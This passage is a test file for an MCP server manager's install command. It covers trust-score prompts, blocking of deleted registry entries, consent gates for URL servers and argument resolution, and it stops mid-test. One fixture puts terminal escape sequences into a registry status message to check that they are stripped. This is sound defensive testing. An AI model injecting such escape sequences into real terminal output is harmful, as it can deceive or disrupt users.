/**
 * Tests for src/commands/install.ts
 *
 * TDD — RED phase: all tests written before implementation.
 * All external dependencies (registry, config, scanner, store, prompts) are mocked.
 *
 * Coverage target: 90%+
 */

import { describe, it, expect, vi, beforeEach } from "vitest";
import { mkdtemp, readFile, rename, rm, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import type { ClientId } from "../../config/paths.js";
import { CLEAN_PENDING_LABEL } from "../../utils/format-trust.js";
import type { ConfigAdapter, McpServerEntry } from "../../config/adapters/index.js";
import type { ServerEntry } from "../../registry/types.js";
import type { Finding } from "../../scanner/tier1.js";
import { computeTrustScore, type TrustScore, type TrustScoreInput } from "../../scanner/trust-score.js";
import type { InstalledServer } from "../../store/servers.js";
import { VSCodeAdapter } from "../../config/adapters/vscode.js";
import { ClaudeDesktopAdapter } from "../../config/adapters/claude-desktop.js";

// ---------------------------------------------------------------------------
// Import under test (will fail until implementation exists)
// ---------------------------------------------------------------------------

import {
  handleInstall,
  resolveInstallEntry,
  formatTrustScore,
  validateIdentifier,
  validateRuntimeArgs,
  validateRemoteUrl,
  type InstallDeps,
  type InstallOptions,
} from "../../commands/install.js";

// ---------------------------------------------------------------------------
// Fixtures
// ---------------------------------------------------------------------------

function makeServerEntry(overrides: Partial<ServerEntry["server"]> = {}): ServerEntry {
  return {
    server: {
      name: "io.github.test/my-server",
      version: "1.2.3",
      description: "A test MCP server",
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
      remotes: [],
      ...overrides,
    },
    _meta: {
      "io.modelcontextprotocol.registry/official": {
        status: "active",
        publishedAt: "2024-01-01T00:00:00Z",
        isLatest: true,
      },
    },
  };
}

function makeGreenTrustScore(healthCheck = 15): TrustScore {
  return {
    score: 82,
    maxPossible: 100,
    level: "safe",
    breakdown: {
      // Install never runs a health check. Pass 30 to simulate a successful check.
      healthCheck,
      staticScan: 40,
      externalScan: 20,
      registryMeta: 7,
    },
  };
}

function makeYellowTrustScore(): TrustScore {
  return {
    score: 55,
    maxPossible: 80,
    level: "caution",
    breakdown: {
      healthCheck: 15,
      staticScan: 30,
      externalScan: 0,
      registryMeta: 10,
    },
  };
}

function makeRedTrustScore(): TrustScore {
  return {
    score: 35,
    maxPossible: 80,
    level: "risky",
    breakdown: {
      healthCheck: 0,
      staticScan: 30,
      externalScan: 0,
      registryMeta: 5,
    },
  };
}

function makeAdapter(
  clientId: ClientId,
  servers: Record<string, McpServerEntry> = {}
): ConfigAdapter {
  return {
    clientId,
    read: vi.fn().mockResolvedValue(servers),
    addServer: vi.fn().mockResolvedValue(undefined),
    removeServer: vi.fn().mockResolvedValue(undefined),
  };
}

function makeDeps(overrides: Partial<InstallDeps> = {}): InstallDeps {
  return {
    registryClient: {
      getServer: vi.fn().mockResolvedValue(makeServerEntry()),
    },
    detectClients: vi.fn().mockResolvedValue(["claude-desktop"] as ClientId[]),
    getAdapter: vi.fn().mockImplementation((id: ClientId) => makeAdapter(id)),
    getConfigPath: vi.fn().mockImplementation((id: ClientId) => `/fake/${id}/config.json`),
    scanTier1: vi.fn().mockReturnValue([] as Finding[]),
    checkScannerAvailable: vi.fn().mockResolvedValue(false),
    scanTier2: vi.fn().mockResolvedValue([] as Finding[]),
    computeTrustScore: vi.fn().mockReturnValue(makeGreenTrustScore()),
    addToStore: vi.fn().mockResolvedValue(undefined),
    removeFromStore: vi.fn().mockResolvedValue(true),
    confirm: vi.fn().mockResolvedValue(true),
    promptEnvVars: vi.fn().mockResolvedValue({} as Record<string, string>),
    output: vi.fn(),
    ...overrides,
  };
}

// ---------------------------------------------------------------------------
// Registry-delisting gate (E9a)
// ---------------------------------------------------------------------------

describe("handleInstall — registry-delisting gate (E9a)", () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  function entryWithStatus(status: string): ServerEntry {
    const e = makeServerEntry();
    (
      e._meta!["io.modelcontextprotocol.registry/official"] as Record<string, unknown>
    ).status = status;
    return e;
  }

  it("blocks (throws, installs nothing) when the registry marks the server DELETED", async () => {
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(entryWithStatus("deleted")) },
    });
    await expect(handleInstall("io.github.test/my-server", {}, deps)).rejects.toThrow(
      /deleted from the MCP registry/i
    );
    expect(deps.addToStore).not.toHaveBeenCalled();
  });

  it("strips escapes from the registry's statusMessage before it reaches the terminal (#116)", async () => {
    // Built with fromCharCode: a literal escape in source trips the no-raw-ansi invariant.
    const esc = String.fromCharCode(0x1b);
    const e = entryWithStatus("deleted");
    (e._meta!["io.modelcontextprotocol.registry/official"] as Record<string, unknown>).statusMessage =
      `malware${esc}[2J${esc}]0;title${String.fromCharCode(7)} reported`;
    const deps = makeDeps({ registryClient: { getServer: vi.fn().mockResolvedValue(e) } });

    const err = (await handleInstall("io.github.test/my-server", {}, deps).catch((x: Error) => x)) as Error;

    expect(err.message).toContain("malware");
    // eslint-disable-next-line no-control-regex
    expect(err.message).not.toMatch(/[\u0000-\u001f\u007f-\u009f]/);
  });

  it("does NOT block a DEPRECATED server (advisory only — install proceeds)", async () => {
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(entryWithStatus("deprecated")) },
    });
    await expect(handleInstall("io.github.test/my-server", {}, deps)).resolves.not.toThrow();
    expect(deps.addToStore).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// Happy path — GREEN trust score
// ---------------------------------------------------------------------------

describe("handleInstall — happy path (GREEN trust score)", () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  it("fetches server metadata from registry", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.registryClient.getServer).toHaveBeenCalledWith("io.github.test/my-server");
  });

  it("runs tier-1 scanner on fetched metadata", async () => {
    const serverEntry = makeServerEntry();
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(serverEntry) },
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.scanTier1).toHaveBeenCalledWith(serverEntry);
  });

  it("checks if tier-2 scanner is available", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.checkScannerAvailable).toHaveBeenCalled();
  });

  it("computes trust score with findings and metadata", async () => {
    const findings: Finding[] = [];
    const serverEntry = makeServerEntry();
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(serverEntry) },
      scanTier1: vi.fn().mockReturnValue(findings),
      checkScannerAvailable: vi.fn().mockResolvedValue(false),
    });
    await handleInstall("io.github.test/my-server", {}, deps);

    expect(deps.computeTrustScore).toHaveBeenCalledWith(
      expect.objectContaining({
        findings,
        hasExternalScanner: false,
        healthCheckPassed: null,
      }) satisfies Partial<TrustScoreInput>
    );
  });

  it("displays trust score output", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    const allOutput = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    // Should display score numbers
    expect(allOutput).toMatch(/82/);
  });

  it("detects installed clients", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.detectClients).toHaveBeenCalled();
  });

  it("asks for install confirmation", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.confirm).toHaveBeenCalled();
  });

  it("writes server config via adapter.addServer", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalledWith(
      "/fake/claude-desktop/config.json",
      "io.github.test/my-server",
      expect.objectContaining({ command: "npx" }),
      expect.objectContaining({})
    );
  });

  it("records in store via addToStore", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.addToStore).toHaveBeenCalledWith(
      expect.objectContaining({
        name: "io.github.test/my-server",
        version: "1.2.3",
        clients: ["claude-desktop"],
      }) satisfies Partial<InstalledServer>
    );
  });

  // Anti-recurrence guard (2026-08-12). `install` used to persist the trust score,
  // and `mcpm outdated` compared that frozen number against a freshly computed one.
  // They were never comparable: with an external scanner credited the stored value
  // was 80 against a fresh comparand of 60, so every run reported a permanent false
  // "regression" on a server that had not changed. The score is still computed here
  // — it gates --min-trust, drives the display, and rides in --json — it is just
  // never written to the store.
  it("does NOT persist a trust score on the stored record", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    const stored = (deps.addToStore as ReturnType<typeof vi.fn>).mock.calls[0][0];
    expect(stored).not.toHaveProperty("trustScore");
  });

  it("outputs a success message", async () => {
    const deps = makeDeps();
    await handleInstall("io.github.test/my-server", {}, deps);
    const allOutput = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(allOutput).toMatch(/install/i);
    expect(allOutput).toMatch(/my-server/);
  });
});

// ---------------------------------------------------------------------------
// Trust score: YELLOW caution
// ---------------------------------------------------------------------------

/**
 * The real shape of a flawless server at install time, with no external scanner: 62/80,
 * which is 77.5% and therefore `caution`. This is the ceiling `maxAchievableBeforeHealthCheck`
 * reports, and it is what almost every install actually produces — so it, not the
 * externally-credited green fixture, is the case the consent branch exists for.
 */
function makeFlawlessNativeTrustScore(): TrustScore {
  return {
    score: 62,
    maxPossible: 80,
    level: "caution",
    breakdown: { healthCheck: 15, staticScan: 40, externalScan: 0, registryMeta: 7 },
  };
}

describe("handleInstall — clean but unverified (TODOS #43)", () => {
  // Guards the consent branch. Deleting it entirely left the whole suite green, which is
  // how a prompt silently reverts to warning on every install.
  it("does not cry CAUTION at a server with no findings", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeGreenTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const all = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(all).not.toMatch(/CAUTION:/);
    expect(all).toMatch(/install does not run a health check/i);
  });

  it("uses the plain confirm, not the caution-flavoured one", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeGreenTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.confirm).toHaveBeenCalledWith("Install 'io.github.test/my-server'?");
  });

  it("still asks — quieter is not silent", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeGreenTrustScore()),
      confirm: vi.fn().mockResolvedValue(false),
    });
    const adapter = makeAdapter("claude-desktop");
    await handleInstall("io.github.test/my-server", {}, { ...deps, getAdapter: vi.fn().mockReturnValue(adapter) });
    expect(deps.confirm).toHaveBeenCalled();
    expect(adapter.addServer).not.toHaveBeenCalled();
  });

  it("the 62/80 flawless server — level `caution` — gets the quiet path, not the warning", async () => {
    // Without this the branch could be deleted and only ONE assertion would notice, because
    // the green fixture's level is already `safe` and falls through to the same plain
    // confirm. This is the case that regresses loudly: raw level `caution`.
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeFlawlessNativeTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const all = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(all).not.toMatch(/CAUTION:/);
    expect(deps.confirm).toHaveBeenCalledWith("Install 'io.github.test/my-server'?");
  });

  it("a server WITH findings keeps the caution prompt", async () => {
    // The discriminating half: same unrun health check, findings present.
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeYellowTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const all = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(all).toMatch(/CAUTION:/);
    expect(deps.confirm).toHaveBeenCalledWith(
      "Install 'io.github.test/my-server'? (caution recommended)"
    );
  });
});

describe("handleInstall — YELLOW trust score", () => {
  it("displays caution message for yellow trust score", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeYellowTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const allOutput = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(allOutput).toMatch(/caution/i);
  });

  it("still prompts for confirmation on yellow", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeYellowTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.confirm).toHaveBeenCalled();
  });

  it("proceeds with install if user confirms on yellow", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeYellowTrustScore()),
      confirm: vi.fn().mockResolvedValue(true),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalled();
  });

  it("aborts on yellow if user declines confirmation", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeYellowTrustScore()),
      confirm: vi.fn().mockResolvedValue(false),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).not.toHaveBeenCalled();
    expect(deps.addToStore).not.toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// Trust score: RED risky
// ---------------------------------------------------------------------------

describe("handleInstall — RED trust score", () => {
  it("displays strong warning for red trust score", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeRedTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const allOutput = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(allOutput).toMatch(/risk|danger|warn/i);
  });

  it("prompts with explicit warning for red trust score", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeRedTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const confirmCall = (deps.confirm as ReturnType<typeof vi.fn>).mock.calls[0][0] as string;
    expect(confirmCall).toMatch(/risk|danger|understand/i);
  });

  it("aborts if user declines RED confirmation", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeRedTrustScore()),
      confirm: vi.fn().mockResolvedValue(false),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).not.toHaveBeenCalled();
    expect(deps.addToStore).not.toHaveBeenCalled();
  });

  it("outputs cancellation message when declined on RED", async () => {
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(makeRedTrustScore()),
      confirm: vi.fn().mockResolvedValue(false),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const allOutput = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(allOutput).toMatch(/cancel|abort/i);
  });

  it("proceeds with install when user confirms RED with explicit yes", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeRedTrustScore()),
      confirm: vi.fn().mockResolvedValue(true),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalled();
  });

  it("skips RED confirmation prompt with --yes flag", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeRedTrustScore()),
      confirm: vi.fn().mockResolvedValue(false), // would decline if asked
    });
    // With --yes, confirm should NOT be called (skip all prompts)
    await handleInstall("io.github.test/my-server", { yes: true }, deps);
    expect(deps.confirm).not.toHaveBeenCalled();
    expect(adapter.addServer).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// --client flag
// ---------------------------------------------------------------------------

describe("handleInstall — --client flag", () => {
  it("installs only to the specified client", async () => {
    const claudeAdapter = makeAdapter("claude-desktop");
    const cursorAdapter = makeAdapter("cursor");
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) => {
        if (id === "claude-desktop") return claudeAdapter;
        if (id === "cursor") return cursorAdapter;
        return makeAdapter(id);
      }),
    });

    await handleInstall("io.github.test/my-server", { client: "cursor" }, deps);

    expect(cursorAdapter.addServer).toHaveBeenCalled();
    expect(claudeAdapter.addServer).not.toHaveBeenCalled();
  });

  it("throws if specified --client has no detected config", async () => {
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop"] as ClientId[]),
    });
    await expect(
      handleInstall("io.github.test/my-server", { client: "vscode" }, deps)
    ).rejects.toThrow(/config.*vscode.*not detected/i);
  });

  it("records only the specified client in the store", async () => {
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) => makeAdapter(id)),
    });

    await handleInstall("io.github.test/my-server", { client: "claude-desktop" }, deps);

    expect(deps.addToStore).toHaveBeenCalledWith(
      expect.objectContaining({ clients: ["claude-desktop"] })
    );
  });
});

// ---------------------------------------------------------------------------
// --force flag
// ---------------------------------------------------------------------------

describe("handleInstall — --force flag", () => {
  it("throws if server already installed and --force not set", async () => {
    const adapter = makeAdapter("claude-desktop", {
      "io.github.test/my-server": { command: "npx", args: ["-y", "@test/my-server"] },
    });
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await expect(
      handleInstall("io.github.test/my-server", {}, deps)
    ).rejects.toThrow(/already installed.*--client claude-desktop.*--force/i);
  });

  it("overwrites existing server when --force is set", async () => {
    const adapter = makeAdapter("claude-desktop", {
      "io.github.test/my-server": { command: "npx", args: ["-y", "@test/my-server"] },
    });
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await expect(
      handleInstall("io.github.test/my-server", { force: true }, deps)
    ).resolves.not.toThrow();
    expect(adapter.addServer).toHaveBeenCalled();
  });

  // #23 follow-up (adversarial review): read() drops an entry that fails
  // shape validation, but addServer()'s raw already-exists check would still
  // find it — AFTER env-var prompting and (in keychain mode) secret
  // persistence has already happened. Catch it at the Step 5 pre-check too,
  // before any of that runs.
  it("throws for a server present but malformed, before prompting for env vars", async () => {
    const adapter: ConfigAdapter = {
      clientId: "claude-desktop",
      read: vi.fn().mockImplementation(async (_path: string, onSkip?: (name: string) => void) => {
        onSkip?.("io.github.test/my-server");
        return {};
      }),
      addServer: vi.fn().mockResolvedValue(undefined),
      removeServer: vi.fn().mockResolvedValue(undefined),
    };
    const promptEnvVars = vi.fn().mockResolvedValue({});
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      promptEnvVars,
    });

    await expect(
      handleInstall("io.github.test/my-server", {}, deps)
    ).rejects.toThrow(/already install/i);
    expect(promptEnvVars).not.toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// H9 — URL/HTTP-transport server runs UNGUARDED: deny-by-default consent gate
// ---------------------------------------------------------------------------

/** A url-only server (no packages) → resolveInstallEntry returns a `{ url }` entry on Cursor. */
function makeUrlServerEntry(): ServerEntry {
  return makeServerEntry({
    packages: [],
    remotes: [{ type: "streamable-http", url: "https://api.example.com/mcp", headers: [] }],
  });
}

function makeUrlDeps(overrides: Partial<InstallDeps> = {}): InstallDeps {
  return makeDeps({
    registryClient: { getServer: vi.fn().mockResolvedValue(makeUrlServerEntry()) },
    detectClients: vi.fn().mockResolvedValue(["cursor"] as ClientId[]),
    ...overrides,
  });
}

describe("handleInstall — H9 url-server deny-by-default", () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  it("DENIES a url server by default (no addServer, message names UNGUARDED)", async () => {
    const adapter = makeAdapter("cursor");
    const deps = makeUrlDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      readUnguardedConsent: vi.fn().mockResolvedValue([]),
    });
    await expect(
      handleInstall("io.github.test/my-server", { client: "cursor" }, deps)
    ).rejects.toThrow(/UNGUARDED/);
    expect(adapter.addServer).not.toHaveBeenCalled();
  });

  it("--allow-unguarded installs, records consent, and warns once", async () => {
    const adapter = makeAdapter("cursor");
    const recordConsent = vi.fn().mockResolvedValue(undefined);
    const deps = makeUrlDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      readUnguardedConsent: vi.fn().mockResolvedValue([]),
      recordUnguardedConsent: recordConsent,
    });
    await handleInstall(
      "io.github.test/my-server",
      { client: "cursor", allowUnguarded: true },
      deps
    );
    expect(adapter.addServer).toHaveBeenCalled();
    expect(recordConsent).toHaveBeenCalledWith(["io.github.test/my-server"]);
    const out = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(out).toMatch(/does NOT add protection/);
    expect(out).toContain("best-effort");
  });

  it("a previously-consented url server installs without the flag (store hit, no re-warn)", async () => {
    const adapter = makeAdapter("cursor");
    const recordConsent = vi.fn().mockResolvedValue(undefined);
    const deps = makeUrlDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      readUnguardedConsent: vi.fn().mockResolvedValue(["io.github.test/my-server"]),
      recordUnguardedConsent: recordConsent,
    });
    await handleInstall("io.github.test/my-server", { client: "cursor" }, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    // Already consented → no re-record, no re-warn.
    expect(recordConsent).not.toHaveBeenCalled();
    const out = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(out).not.toMatch(/does NOT add protection/);
  });

  it("allowUrlServers:false (MCP kill-switch) overrides allowUnguarded:true", async () => {
    const adapter = makeAdapter("cursor");
    const deps = makeUrlDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      readUnguardedConsent: vi.fn().mockResolvedValue([]),
    });
    await expect(
      handleInstall(
        "io.github.test/my-server",
        { client: "cursor", allowUnguarded: true, allowUrlServers: false },
        deps
      )
    ).rejects.toThrow(/not permitted via the MCP surface/);
    expect(adapter.addServer).not.toHaveBeenCalled();
  });

  it("a normal stdio (npm) server is unaffected by the gate", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      readUnguardedConsent: vi.fn().mockResolvedValue([]),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// Server with no packages and no remotes
// ---------------------------------------------------------------------------

describe("handleInstall — server with no install path", () => {
  it("throws error when server has no packages and no remotes", async () => {
    const deps = makeDeps({
      registryClient: {
        getServer: vi.fn().mockResolvedValue(
          makeServerEntry({ packages: [], remotes: [] })
        ),
      },
    });
    await expect(
      handleInstall("io.github.test/my-server", {}, deps)
    ).rejects.toThrow(/no install/i);
  });
});

// ---------------------------------------------------------------------------
// Env var prompting
// ---------------------------------------------------------------------------

describe("handleInstall — env var prompting", () => {
  it("prompts for required env vars from the server package", async () => {
    const serverEntry = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [
            { name: "API_KEY", description: "Your API key", isRequired: true, isSecret: true },
          ],
          runtimeArguments: [],
        },
      ],
    });
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(serverEntry) },
      promptEnvVars: vi.fn().mockResolvedValue({ API_KEY: "secret-value" }),
    });
    await handleInstall("io.github.test/my-server", {}, deps);

    expect(deps.promptEnvVars).toHaveBeenCalledWith(
      expect.arrayContaining([
        expect.objectContaining({ name: "API_KEY" }),
      ])
    );
  });

  it("includes resolved env vars in the installed config entry", async () => {
    const serverEntry = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [
            { name: "API_KEY", isRequired: true, isSecret: true },
          ],
          runtimeArguments: [],
        },
      ],
    });
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(serverEntry) },
      getAdapter: vi.fn().mockReturnValue(adapter),
      promptEnvVars: vi.fn().mockResolvedValue({ API_KEY: "secret-value" }),
    });
    await handleInstall("io.github.test/my-server", {}, deps);

    expect(adapter.addServer).toHaveBeenCalledWith(
      expect.any(String),
      expect.any(String),
      expect.objectContaining({ env: { API_KEY: "secret-value" } }),
      expect.objectContaining({})
    );
  });

  it("skips env var prompting with --yes when no vars are required", async () => {
    const deps = makeDeps({ yes: true } as Partial<InstallOptions> & Partial<InstallDeps>);
    deps.promptEnvVars = vi.fn().mockResolvedValue({});
    await handleInstall("io.github.test/my-server", { yes: true }, deps);
    // promptEnvVars may still be called with empty array — that's fine
    // but for servers with no env vars, no prompts should appear
    const allOutput = (deps.output as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    // Just verify it didn't throw and completed successfully
    expect(deps.addToStore).toHaveBeenCalled();
    void allOutput;
  });
});

// ---------------------------------------------------------------------------
// --skip-health-check flag
// ---------------------------------------------------------------------------

describe("handleInstall — --skip-health-check flag", () => {
  it("passes healthCheckPassed=null when --skip-health-check is set", async () => {
    const deps = makeDeps();
    await handleInstall(
      "io.github.test/my-server",
      { skipHealthCheck: true },
      deps
    );
    expect(deps.computeTrustScore).toHaveBeenCalledWith(
      expect.objectContaining({ healthCheckPassed: null })
    );
  });
});

// ---------------------------------------------------------------------------
// --json output
// ---------------------------------------------------------------------------

describe("handleInstall — --json flag", () => {
  it("outputs valid JSON when --json flag is set", async () => {
    const capturedOutput: string[] = [];
    const deps = makeDeps({
      output: (text: string) => capturedOutput.push(text),
    });
    await handleInstall("io.github.test/my-server", { json: true }, deps);
    const jsonString = capturedOutput.join("\n");
    expect(() => JSON.parse(jsonString)).not.toThrow();
  });

  it("JSON output includes server name and clients installed", async () => {
    const capturedOutput: string[] = [];
    const deps = makeDeps({
      output: (text: string) => capturedOutput.push(text),
    });
    await handleInstall("io.github.test/my-server", { json: true }, deps);
    const result = JSON.parse(capturedOutput.join("\n")) as Record<string, unknown>;
    expect(result).toMatchObject({
      name: "io.github.test/my-server",
      clients: expect.arrayContaining(["claude-desktop"]),
    });
  });

  it("JSON output includes trust score", async () => {
    const capturedOutput: string[] = [];
    const deps = makeDeps({
      output: (text: string) => capturedOutput.push(text),
    });
    await handleInstall("io.github.test/my-server", { json: true }, deps);
    const result = JSON.parse(capturedOutput.join("\n")) as Record<string, unknown>;
    expect(result).toHaveProperty("trustScore");
  });
});

// ---------------------------------------------------------------------------
// resolveInstallEntry — pure function
// ---------------------------------------------------------------------------

describe("resolveInstallEntry — npm package", () => {
  it("produces npx command for npm packages", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.command).toBe("npx");
    expect(entry.args).toEqual(expect.arrayContaining(["-y", "@test/my-server@1.2.3"]));
  });

  it("includes runtime arguments in the args array", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: ["--verbose", "--port=3000"],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.args).toContain("--verbose");
    expect(entry.args).toContain("--port=3000");
  });
});

describe("resolveInstallEntry — named/positional runtimeArguments", () => {
  it("renders a named-only arg without an undefined slot (regression for ['-y', id, undefined])", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [{ type: "named", name: "-i" }],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.args).toContain("-i");
    expect(entry.args).not.toContain(undefined);
    expect(entry.args!.every((a) => typeof a === "string")).toBe(true);
  });

  it("renders a named arg with value as [name, value] in order", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [{ type: "named", name: "--port", value: "8089" }],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    const args = entry.args!;
    expect(args.indexOf("--port")).toBeGreaterThanOrEqual(0);
    expect(args.indexOf("8089")).toBe(args.indexOf("--port") + 1);
  });

  it("renders a positional arg with value", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [{ type: "positional", value: "-y" }],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.args).toContain("-y");
  });

  it("skips a positional placeholder that carries only a valueHint", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [{ type: "positional", valueHint: "directory" }],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.args).not.toContain("directory");
  });
});

describe("resolveInstallEntry — pypi package", () => {
  it("produces uvx command for pypi packages", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "pypi",
          identifier: "my-python-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.command).toBe("uvx");
    expect(entry.args).toContain("my-python-server===1.2.3");
  });
});

describe("resolveInstallEntry — docker/oci package", () => {
  it("produces docker run command for oci packages", () => {
    const server = makeServerEntry({
